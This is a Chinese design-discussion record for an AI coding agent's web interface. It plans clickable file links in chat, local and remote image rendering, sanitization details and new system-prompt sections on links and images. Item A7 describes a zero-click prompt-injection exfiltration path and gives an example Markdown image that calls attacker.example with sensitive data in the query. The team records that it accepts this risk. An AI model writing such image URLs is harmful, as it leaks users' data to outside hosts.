# 讨论记录与已确认要点

> 2026-11-29 开始与用户逐项讨论，每确认一项就更新本文。正式方案见 01–04。

## 1. 背景与动机

上一轮（[双工作区 Files](../../2026-11-27-dual-workspace-files/README.md)）已经做好了右侧 Files 面板。Files 预览 Markdown 时，用的就是聊天的 `MarkdownBlock` 组件。现在还差两件事：

1. agent 在主会话或 Sidechat 里提到文件时，用户不能点一下就在 Files 里打开。
2. Files 预览 Markdown 文档时，文档里引用的本地图片不显示。

讨论起点是用户与 Codex 的一次会话，原文见 §7。后来用户把需求拆成两个议题：

- 议题 A 是本议题，只用现有两个根目录。
- 议题 B 是让 Files 能像 VS Code 那样打开任意文件夹，另行规划。

## 2. 已确认：范围与文档设置

| 决策项 | 结论 |
|---|---|
| 议题拆分 | 拆成 A、B 两个议题，先做 A |
| 端 | 以 Web 为主。图片提示词由 Web 和 TUI 共用，所以 TUI 的图片显示一起改（A9，2026-11-29 追加） |
| 根目录 | 只用现有的 `Workspace` 和 Session `scratch/`，不改 `FileRoot` 协议 |
| 文档落点 | `docs/problem-lists/2026-11-29-chat-file-links/improve-1/` |
| 关键改动清单 | 02 不写 |
| 参考项目 | 写 03，对照 Codex、DSH、Kimi Code、ZCode、OpenCode |
| 侦察（investigation） | 不做，现有资料已经够用 |

## 3. 已确认：逐项决策

| 编号 | 决策项 | 结论 | 状态 |
|---|---|---|---|
| A1 | 聊天里哪些写法可以点 | 支持两种：Markdown 链接 `[说明](路径)`，以及单独用反引号包住的路径。普通句子里的裸路径、命令和代码块里的内容都不处理，避免把示例或命令参数误当成链接。主会话和 Sidechat 用同一套规则，点击后都在右侧 Files 打开。 | 已确认 |
| A2 | 路径怎么解析 | 解析在前端完成，用所属主会话的文件范围（`UiSessionFileScope` 的 `workspaceDirectory` 与 `sessionRootPath`），Sidechat 也用主会话的。读文件时仍由服务端路径守卫把关。规则如下：<br>1. **绝对路径**（POSIX 或 Windows 盘符）：落在 Workspace 下就开 Workspace 根，落在 scratch 下就开 Session 根；两者都匹配时取更长、更具体的那个；都不匹配交给 A5。<br>2. **相对路径**：绑了 Workspace 从项目根算，没绑从 scratch 算。<br>3. **单个文件名**：按相对路径处理，不做后缀匹配或同名搜索，找不到交给 A5。<br>4. **不识别**：`file://`、`~/`、用 `..` 跑出根目录的路径，按普通文本显示。<br>5. **会话换项目后**：绝对路径仍指向原位置，不在当前范围就交给 A5；相对路径跟着当前项目走。<br>6. **路径比较**：只做文本规整（统一分隔符、处理 `.` 和 `..`，Windows 不区分大小写），前端不解析软链接。<br>不采用 Codex 的后缀匹配和 Kimi Code 的“按本轮工具路径推断”，因为同一写法可能打开不同文件。 | 已确认 |
| A3 | 提示词怎么要求 agent 写文件引用 | **链接目标写绝对路径，链接文字写项目内相对路径**（Workspace 外的文件写文件名），例如 `[src/app.ts:42](/Users/me/proj/src/app.ts:42)`。目标用绝对路径，是为了会话换项目后旧链接不指错；文字用相对路径，是因为 TUI 只显示文字（`safeHyperlink` 只放行 http/https），这样也能看出文件在哪，重名文件也自然区分。<br>规则放在 `primary/base.md` 的 `# Tone & Output` 下，新开小节 `## File links`，定稿文本见 §3.1。只给已存在的文件加链接，目录不加；只约束格式，不要求每次提到文件都加链接。<br>联动改动：`primary/tasks/plan.md` 的 “line ranges” 改为 “line numbers”；改完提示词要跑 `prompt:generate`。子代理提示词不改，它已要求反引号路径，由 A1 兜底。<br>不采用的方案：目标也写相对路径（旧链接会指错）；给每轮回复记录工作区（要改 agent、server、SDK 三处，且旧消息仍无此字段）。<br>已知代价：每个链接多十几个 token；模型可能拼错路径，此时按 A5 提示找不到；导出时带出本机路径；TUI 里能看但点不了（放行 `file://` 属 TUI 改动，不在本轮）。 | 已确认（经 Pi 评审修订） |
| A4 | 点击后怎么打开 | 1. **渲染时识别（在 DOMPurify 之前）**：`marked` 渲染器的 `link` 钩子把非 `http`、`mailto`、页内锚点的链接输出成 `<a data-file-ref="原始目标" title="完整路径">`，不保留 `href`；`codespan` 钩子对整段内容就是一个文件路径的反引号也这样包一层，判断标准是：不含空格和代码符号（引号、花括号、`=`、`;`、`,`、`*`、`?` 等），可带 `:行号`，且最后一段是认得的文件名。认得的文件名有三类：扩展名在清单里（如 `.ts`、`.md`、`.png`，不分大小写）；固定文件名（如 `Makefile`、`README`、`LICENSE`、`yarn.lock`）；常见点文件（如 `.env`、`.env.local`、`.gitignore`）。`.log`、`.lock`、`.patch`、`.properties` 前面要带目录，否则和 `console.log` 这类写法分不开。`()[]` 只在带目录时放行，用于 `app/[id]/page.tsx`。清单以 `file-ref-target.ts` 为准。因此 `/help`、`TCP/IP`、`process.env`、`.then` 和反引号里的目录都不可点。常见的框架名和对象成员写法（`node.js`、`next.js`、`res.json` 等）单独列为不是文件，带目录或行号时仍可点；清单之外的同类写法仍会被当成文件，点开后按 A5 提示。Markdown 链接不受这套规则限制（2026-11-29 验收后收紧，见 §6）。`data-*` 能通过 DOMPurify，避开 `C:/…`、`app.ts:42` 被删的问题；没有 `href`，中键或新标签页打开也不会按网址请求。由 `MarkdownBlock` 的开关（如 `fileLinks`，默认关）启用，只在聊天里打开，Files 文档预览保持现有的相对链接逻辑。流式回复和完成后的回复共用同一个解析器，因此流式回复里的链接也能点。<br>2. **点击处理**：主会话消息列表、Sidechat、子代理对话（`SubagentConversationBody`）三个容器统一拦截 `[data-file-ref]` 的点击，按 A2 解析后调用已有的 `FileOpener` / `openFile`（会打开右栏、复用 Files 标签、展开上层目录、选中并预览）。元素带 `role="link"`、`tabindex="0"`，回车等同点击。<br>3. **行号**：只认结尾的 `:42` 或 `:42:7`（列号先忽略），兼容 `#L42`；其他位置的 `#` 视为文件名的一部分。`openFile` 的参数在 Web 端加可选的 `line`，SDK 的 `FileRef` 不改。带行号时，源码视图滚到该行并短暂高亮；Markdown 文件带行号时切到源码视图。同一文件不同行号复用同一个 Files 标签。<br>4. **样式**：Markdown 链接用普通链接样式；反引号路径保持代码样式，悬停时才出现下划线和手形光标。<br>不做：渲染时检查文件是否存在（交给 A5）；处理用户自己发出的消息。 | 已确认 |
| A5 | 打不开时怎么办 | 打不开的原因统一在 Files 预览区说明，聊天区不另外弹提示（Web 端也没有通用 toast）。<br>1. 根内文件已删除或移动：复用现有的 “This file was moved or deleted.” 说明。<br>2. 根内但目标是目录：在文件树里展开并选中，不打开预览。（写 01 时核实：服务端对目录的预览请求返回 404 `FILE_NOT_FOUND`，见 `path-guard.ts` 的 “Not a regular file”，前端分不清“目录”和“不存在”。所以改为：预览返回 404 时，查已加载的父目录列表里这个条目的类型，是目录就展开它，否则按情况 1 处理。不改服务端。）<br>3. 无权限、读取失败、太大：复用现有说明页。<br>4. **绝对路径不在两个根里**：新增预览状态，说明“不在本会话的 Workspace 或 Session 里”，显示完整路径（可完整选中，长路径换行不截断），提供“复制路径”。不提供“用编辑器打开”，因为 `FileOpenRequest` 只接受“根 + 根内路径”，打开任意路径属于议题 B；B 以后可以在这个状态里加“打开所在文件夹”。<br>5. 用 `..` 跑出根的相对路径、`~/`、`file://`：渲染时就不当链接，按普通文本显示。 | 已确认 |
| A6 | Files 预览 Markdown 时的本地图片 | 沿用 `MarkdownBlock` 已有的“渲染后补全”模式（同 `enhanceMath`、`enhanceMermaidBlocks`，返回 `cancel`）。<br>1. **渲染时不让图片自己加载**：`marked` 的 `image` 钩子输出 `<img data-file-src="原始地址" alt="…">`，不写 `src`；清理时禁掉 `src`、`srcset` 等会触发加载的属性，文档里的原始 HTML `<img src="https://…">` 也不会加载。<br>2. **宿主传入读取函数**：`MarkdownBlock` 加可选属性 `loadImage(src)`，返回图片地址或空；有它才保留 `<img>` 并在 effect 里补 `src`。组件不知道根目录、接口、标签页。Files 预览负责解析：相对路径从文档所在目录算、不能跑出当前根；绝对路径按 A2 映射到两个根；`http(s)://`、`data:`、`file://` 不加载。读取复用文件客户端的 `readFile`（PNG、JPEG、GIF、WebP，10 MiB 上限，ObjectURL）。<br>3. **失败时**（远程图、不存在、格式不支持、超限）：显示写着替代文字的小占位，没有替代文字就写文件名，不显示浏览器的“图片损坏”图标。<br>4. **取消与释放**：切换文件、切换会话、卸载时取消未完成的请求，并释放 ObjectURL；同一篇文档里同一张图只读一次。<br>5. **刷新**：文档文本变化时重新补全；只有图片文件本身变化时不自动刷新，重新打开即可。<br>不做：SVG（可带脚本）；点图放大或在 Files 里打开；不改格式和大小限制。<br>本项推翻了上一轮“Markdown 预览禁用图片”的决定，02 要列出需同步修改的 [Files 前端交互文档](../../../ohbaby-web/2026-11-27-dual-workspace-files/04-interaction-states.md)。 | 已确认 |
| A7 | 聊天回复里的图片 | 现状：聊天的 `MarkdownBlock` 和流式渲染都按默认配置加载图片，本地绝对路径会被当成 daemon 网址而裂图。<br>1. **本地图片和 Files 共用 A6 的机制**：主会话、Sidechat、子代理对话都传 `loadImage`，路径按 A2 解析（绝对路径落在两个根里才读，相对路径从默认根算）。根外的图片（如 `/tmp`）和读取失败的图片显示占位。<br>2. **对话里的远程图片直接显示**：主会话、Sidechat、子代理对话里模型写的 `http(s)` 图片直接加载，带 `referrerpolicy="no-referrer"`、`loading="lazy"`、`decoding="async"`，服务端不做代理。压缩摘要不直接加载（它是模型对旧内容的改写，可能照抄被注入的网址），仍显示占位。Files 文档预览和命令结果弹窗不变，远程图仍是占位，点击后在新标签页打开。由 `MarkdownBlock` 的新开关控制（默认关）。原始 HTML 的 `img`、`video`、`audio`、`source` 照旧去掉。<br>3. **样式**：图片不套卡片、不加边框，宽度最多 480px 且不超过消息栏，高度最多 360px（等比缩小，小图保持原大小）。远程图加载失败时显示替代文字和原图链接。<br>4. **流式回复期间图片一律显示占位**，回复完成、切到 `MarkdownBlock` 后再加载。<br>5. `data:`、`file:` 图片照旧不加载。<br>不做：点图放大；把普通链接或裸图片网址自动变成图片。<br>代价（用户知情并接受）：网页或仓库文件里的提示词注入，可以让模型写出 `![](https://attacker.example/?d=敏感信息)`，回复一渲染数据就发出去，不需要任何点击。提示词挡不住，`no-referrer` 和懒加载也挡不住。 | 已确认（2026-11-29 改定） |
| A8 | 提示词要不要让模型插图 | 要。提示词告诉模型：对话能显示 Markdown 图片，本地图片和网络图片都行。定稿文本见 §3.2。<br>1. **何时插图**：图片能帮助理解，或用户要看图时。<br>2. **放在哪**：每张图单独成段，不插在句子或表格里；默认放在回答末尾，只有正文要对着图逐步讲解（步骤截图、前后对比）时才跟着正文放。只靠提示词约束，前端不挪动内容。<br>3. **只给地址**：用户要的是地址时，模型写普通链接，不写图片语法。<br>4. **网络图片地址只用用户给的或工具结果里出现过的**，不许猜。<br>原 A7 第 4 条“提示词不涉及图片，不鼓励 agent 插图”删除。系统提示词里本来就没有这句话，只需要新增一节。<br>不采用：前端把图片统一挪到末尾，这会打乱“看图说话”的回答。 | 已确认 |
| A9 | TUI 里的图片 | 实测 pi-tui 没有图片分支：`![架构图](/tmp/a.png)` 只显示“架构图”，地址丢了。改为显示 `替代文字 (地址)`，没有替代文字就只显示地址，地址统一用行内代码样式；代码块和行内代码里的写法不动；`data:` 图片仍只显示替代文字。做法见 02，用 pi-tui 公开的 `transform` 选项在解析前改写。<br>TUI 不渲染图片本身。<br>已知限制：按 A8 第 3 条写出的普通链接，在支持超链接的终端里只显示链接文字（本地路径会被 `safeHyperlink` 去掉）。这是现有链接的行为，本轮不改。 | 已确认 |

> **编注（2026-11-29，文档审查后）**：决策本身不变，两处实现细节以 02 为准。
> 1. A6 里渲染器输出的是 `<img data-file-src>`，02 改为输出文字占位 `<span data-file-src>`，读取成功后再换成 `img`。这样清理时可以把 `img` 整个禁掉，流式回复也天然显示占位。
> 2. A4 里写的是在三个容器上拦截点击。子代理对话和 Sidechat 其实都渲染 `ConversationStream`，所以 02 只在它上面委托一处，避免一次点击打开两次。
>
> **编注（2026-11-29，图片需求）**：A7 原第 2 条（任何地方都不自动加载远程图片）和原第 4 条（提示词不涉及图片）按用户新需求改掉，另加 A8、A9。A1–A6 不变。

### 3.1 A3 定稿提示词

加在 `packages/ohbaby-agent/src/core/system-prompt/prompts/primary/base.md` 的 `# Tone & Output` 之后。示例本身不要加外层反引号，否则模型会学着用反引号包链接。

```markdown
## File links
- When you mention an existing file the user may want to open (not a directory), write a Markdown link whose target is the file's absolute path. For the label, use the workspace-relative path for workspace files and the file name for anything else: [src/app.ts](/Users/me/proj/src/app.ts), [report.md](/Users/me/.ohbaby/sessions/s1/scratch/report.md).
- To point at a line, append `:line` to both label and target, using a single line number: [src/app.ts:42](/Users/me/proj/src/app.ts:42).
- Wrap targets containing spaces or parentheses in angle brackets: [docs/My Notes.md](</Users/me/proj/docs/My Notes.md>).
- Never put the link inside backticks or code blocks, and never use `file://` or other URI schemes.
```

Pi 评审（`magpie/auto/gemini-4-neon:high`，会话 `chat-file-links-a3-20261129`）带来的其他约束，后续各项要落实：

- DOMPurify 默认会删掉 `C:/…` 和 `app.ts:42` 这类 `href`，前端要在清理之前识别链接目标（A4）。
- 路径里可能有 `#`，不能照搬 `resolveLink` 按 `?#` 截断的做法（A4）。
- Web 端会把子代理对话展示给用户（`SubagentConversationBody`），点击处理要覆盖它（A4）。

### 3.2 A8 定稿提示词

同样加在 `primary/base.md`，接在 `## File links` 之后。

```markdown
## Images
- The chat shows Markdown images. When a picture helps the answer or the user asks to see one, write `![short description](target)`. The target is an absolute path to a file in the workspace or session scratch, or an http(s) URL. Wrap targets containing spaces or parentheses in angle brackets.
- Give each image its own paragraph; never put one inside a sentence or a table. Put images at the end of the answer, unless the text walks through the picture itself.
- If the user wants the address rather than the picture, write a normal link.
- Only use image URLs that came from the user or a tool result. Never guess one.
```

## 4. 已确认：边界（不做的事）

| 项 | 处理 |
|---|---|
| TUI 里的文件链接 | 本轮不做 |
| TUI 渲染图片本身（kitty、iTerm2 图片协议） | 本轮不做（A9 只显示地址） |
| 点图放大、相邻图片排成画廊 | 本轮不做（A7） |
| 普通链接或裸图片网址自动变成图片 | 不做（A7） |
| Files 预览和命令结果弹窗自动加载远程图片 | 不做，保持占位（A7） |
| Files 打开任意文件夹、多个仓库 | 移到议题 B |
| 裸路径、命令、代码块里的路径 | 本轮不识别（A1） |

## 5. 与关联议题的关系

- 依赖双工作区 Files 已有的 `openFile(ref)`、文件树、预览和图片读取接口。
- 上一轮决定 Markdown 预览不加载图片（`media={false}`）。A6 会修改这项决定，修改时要同步更新 Files 前端设计文档。

## 6. 用户确认记录

- 2026-11-29（Codex 会话）：“可以，首版就支持 Markdown 链接和反引号里的文件路径，裸路径、命令和代码块先不扫。主会话和 Sidechat 点了都在右侧 Files 打开。”
- 2026-11-29：确认拆成两个议题，先定 A。
- 2026-11-29：确认 §2 的文档设置全部按默认值。
- 2026-11-29（验收后）：原来的反引号规则会把 `/help`、`TCP/IP`、`process.env` 当成文件。用户确认“收紧规则”，A4 第 1 条按上面的写法修订。仍然不做存在检查。
- 2026-11-29（文档审查后）：§3.2 提示词补了“目标含空格或括号时用尖括号”。原因是 `![a](/x y.png)` 不加尖括号会原样显示成文字，和 `## File links` 的规定保持一致。另定压缩摘要不直接加载远程图（A7）。这两处是审查后补的，待用户确认。
- 2026-11-29（图片需求）：用户提出：① 提示词让模型知道可以直接显示本地图片和网络图片；② 主会话、Sidechat 能渲染图片，也支持只给地址或链接，图片外面不包卡片；③ 删掉“提示词不涉及图片，不鼓励 agent 插图”；④ 插图（尤其外链图）放回答末尾，不插在一段话中间。对照 DSH、Kimi Code、ZCode 后，提出四项建议：对话里网络图直接加载（接受零点击外泄风险）；图片单独成段、默认放末尾；TUI 一起改；“只给地址”指写普通链接。用户：“按建议定”。
- 2026-11-29（收尾）：用户要求处理遗留问题。`node.js`、`res.json` 这类常见写法从反引号识别里排除（A4）；引用不存在的文件仍可点，不做存在检查的设计不变；根外文件点 “Copy path” 后显示 “Copied”；原始 HTML 的 `<input type="image">` 整个删掉，不留裂图。
- 2026-11-29（实施中）：用户反馈对话里的图片整体偏大，要求按原比例缩小。上限从高 480px 改为宽 480px、高 360px（A7）。DSH 是宽 640px、高 360px，ZCode 高度上限也是 360px。

## 7. 原始讨论（用户与 Codex，2026-11-29）

以下只做了最小编辑：删去页面里的代码链接片段，补了小标题。凡是后来被修改或移到议题 B 的观点，都加了“编注”。

### 7.1 第一轮

**用户**：来给我检查下 web 前端现有 file system 中：在对于 markdown 的显示/查看，是否复用了主会话相同的 markdown 渲染组件？我倾向于需要复用。此外：对于 markdown 的渲染，我建议 markdown 中说带带相对路径/图片等也需要能够渲染（这是相对于 filesystem 来说的），对于 agent 在主会话/sidechat 中输出等相关文件的相对路径，建议可点击，点击后跳转到对应右侧栏的文件系统中。详细查看现有代码，然后和我讨论，说说你的建议！

**Codex**：

已经复用了。Files 的 Markdown 渲染视图和主会话、Sidechat 的已完成回复都用同一个 `MarkdownBlock`。公式、Mermaid、表格和代码块复制不需要再做一套。区别是聊天生成中会用 `StreamingMarkdown`，而 Files 保留自己的源码视图，并且明确传了 `media={false}`。所以缺的不是组件复用，而是内联本地图片和从聊天打开文件。

| 场景 | 现在的行为 | 建议 |
|---|---|---|
| Files 里读 `docs/guide.md`，点 `[下一页](./next.md)` | 已经能打开 `docs/next.md`，留在原来的 Workspace 或 Session 根里，并展开祖先目录 | 保留。文档里的路径应该相对于文档所在目录，不是项目根 |
| 同一文档里写 `![截图](./images/setup.png)` | 不显示。当前设计主动禁用了本地和远程图片 | 开放同根内的本地图片，复用 Files 已有的图片读取能力。远程图不自动加载，读不到就显示替代文字 |
| 主会话或 Sidechat 回复里提到 `src/app.ts` | 没接到 Files。右侧栏已经有 `openFile({ sessionId, root, path })`，但聊天没调用它 | 点击后打开或复用右侧 Files，切到对应根、展开目录、选中文件并打开预览。Sidechat 标签保留，不另建一套文件栏 |

现有文档和测试也印证了这个区别。文档内相对文件链接已经接通，禁用内联图片是上一轮明确的取舍，而聊天打开文件的入口是特意留好的。

实现上建议把两件事分开。图片由 Files 提供读取能力，不直接把 media 打开。否则 `./images/setup.png` 会被浏览器当成网页地址，远程图也会一起恢复加载。现有文件接口已经能读取并校验 PNG、JPEG、GIF、WebP，首版沿用这个范围和大小上限，也沿用切换文件或会话时取消旧请求、释放图片地址的做法。共享组件负责把图显示出来，不需要知道 Files 的根目录、接口或标签页。

聊天链接用所属主会话的文件范围。有 Workspace 时，普通相对路径从项目根算。没绑 Workspace 时，从 Session 的 scratch 算。Sidechat 虽有自己的消息 ID，但它用的是主会话的文件范围，Files 后端也不接受 Sidechat ID。有项目时，如果 agent 给的是 Session 产物，就沿用现有提示词里的绝对路径，且只在路径明确落在这两个根之一时转换成可点引用。不去两个根里猜同名文件。还有一个边界值得说清楚，现有消息没保存输出时的工作目录，所以按当前 Workspace 解析的话，会话换项目后，旧回复里的相对链接也会指向新项目。首版倾向于明确这个规则，不为此先加一套历史路径存储。

对照了旁边的项目，OpenCode 也是把本地图片路径和文件点击交给宿主处理，它还区分了显式链接和独立的反引号路径，不会去代码块里找链接。Codex TUI 则先从 Markdown 提取文件引用，再按会话工作目录解析给侧栏。借这两条分工，不照搬它们的导航系统。

建议先确认聊天里哪种写法要能点。首版建议是支持 `[说明](src/app.ts)` 和单独用反引号包住的 `src/app.ts`，先接已完成的回复。普通段落里没加反引号的裸路径、命令和代码块暂时不扫，这样不会把示例或命令参数也变成链接。

### 7.2 第二轮

**用户**：可以，首版就支持 Markdown 链接和反引号里的文件路径，裸路径、命令和代码块先不扫。主会话和 Sidechat 点了都在右侧 Files 打开。继续讨论！可以看看 code-cli/ 下的 dsh/kimi-code/zcode 的做法，说说你的建议！

**Codex**：

建议首版把聊天里的相对路径定义为相对于所属主会话当前的 Files 根目录。主会话和 Sidechat 用同一条规则。用绝对路径明确指向 Workspace 或 Session 里的文件时，就打开对应的根。这个规则最大的取舍是，会话从项目 A 移到项目 B 后，旧回复里的相对链接也会指向 B。

> 编注：第三轮用户提出链接目标写绝对路径，旧回复指向错误项目的问题因此基本消失。相对路径怎么算，在 A2 里定。

三个参考项目里，DSH 的做法最接近想要的交互。它点击后在右侧预览，按点击时会话的工作目录解析，源码还明确写了旧回复会跟着目录变化。它把行号作为打开参数，所以点同一个文件的第 24 行和第 30 行会复用同一个标签。哦宝可以借这两点，但目录基准应跟着 Files。哦宝已经允许“Agent 还在 A 跑，Files 已经切到 B”，这两个目录确实可能不同。

Kimi Code 会利用本轮工具调用里的绝对路径。如果回复写 `src/app.ts`，它会先看本轮有没有唯一匹配的工具路径，找不到才按当前目录推断。这能找回一些 Agent 省略了目录的引用，也会让同一个写法因本轮工具调用不同而打开不同位置。首版建议路径写法固定、解析结果可预期，点击时交给现有 Files 读取。

ZCode 的图片分工值得借鉴。文档预览和聊天共用 `MessageResponse`，本地图片由宿主文件服务读，再交给浏览器展示。哦宝可以照这个分工接现有 Files 图片接口。图片和相对链接仍从 Markdown 文件所在目录算，比如 `docs/guide.md` 里的 `./images/setup.png` 就是 `docs/images/setup.png`。ZCode 这条预览链路传的是工作区根，这一点沿用哦宝已有的文档基准。

接下来想先定会话搬家后旧链接的行为：旧链接跟着当前工作区走，还是保留当时的指向、打不开就提示？

### 7.3 第三轮

**用户**：建议输出时使用绝对路径不就行了吗，你给我的这个会话我在 codex 的 app 中看到的就是：蓝色的部分带有路径解析的可以在侧栏打开。我们的右侧边要支持这样多“仓库”的渲染，目前打开右侧文件栏是默认打开该项目作为项目根目录，所以我说：要支持在文件预览中可以像 vscode/cursor 那样查看任何文件夹，而不只是局限于项目根目录/会话绑定的目录

**Codex**：

对，Agent 输出文件引用时，建议显示简短文件名，链接目标写绝对路径，并允许附带行号。截图里的蓝色链接就是这个体验。这样旧回复里的链接始终指向当时那个路径，会话换项目也不会误开另一个同名文件。已有相对链接仍可按所属会话的默认根解析。Markdown 文档里的相对链接和图片继续从文档所在目录算。

> 编注：以下多文件夹浏览的内容已移到议题 B，这里只作背景保留。

右栏建议做成同一个 Files 面板里可以打开多个目录。首次打开仍显示当前项目，Session 文件保留独立入口，树上加一个“打开文件夹…”。主会话和 Sidechat 点文件链接时，都走同一条打开流程：

- 文件在已打开的目录里，直接展开对应目录、选中文件、打开预览。有行号就定位到那一行。
- 文件在其他目录里，本机版直接把文件所在目录临时加入 Files，再打开预览。
- 文件已经移动或删掉，提示原路径找不到。

本地参考里，ZCode 打开外部目录时，会给文件树传一个临时目录。DSH 则把行号作为预览参数，同一个文件在不同位置仍复用同一个标签。

落到现有代码，目录选择弹窗能复用，后端需要认识额外的浏览根。现在的选择器可以选本机目录，但当前接线会把它注册成项目。Files 的目录列表和文件读取也只认当前项目和 Session 的 scratch。建议给 Files 增加独立的浏览根，让服务端登记目录，复用已有的文件树、预览和路径校验。现有任意目录选择器只在 daemon 监听本机回环地址时可用。建议首版让本机支持选择任意可读文件夹，远程 Web 支持同时浏览服务端明确开放的多个目录。
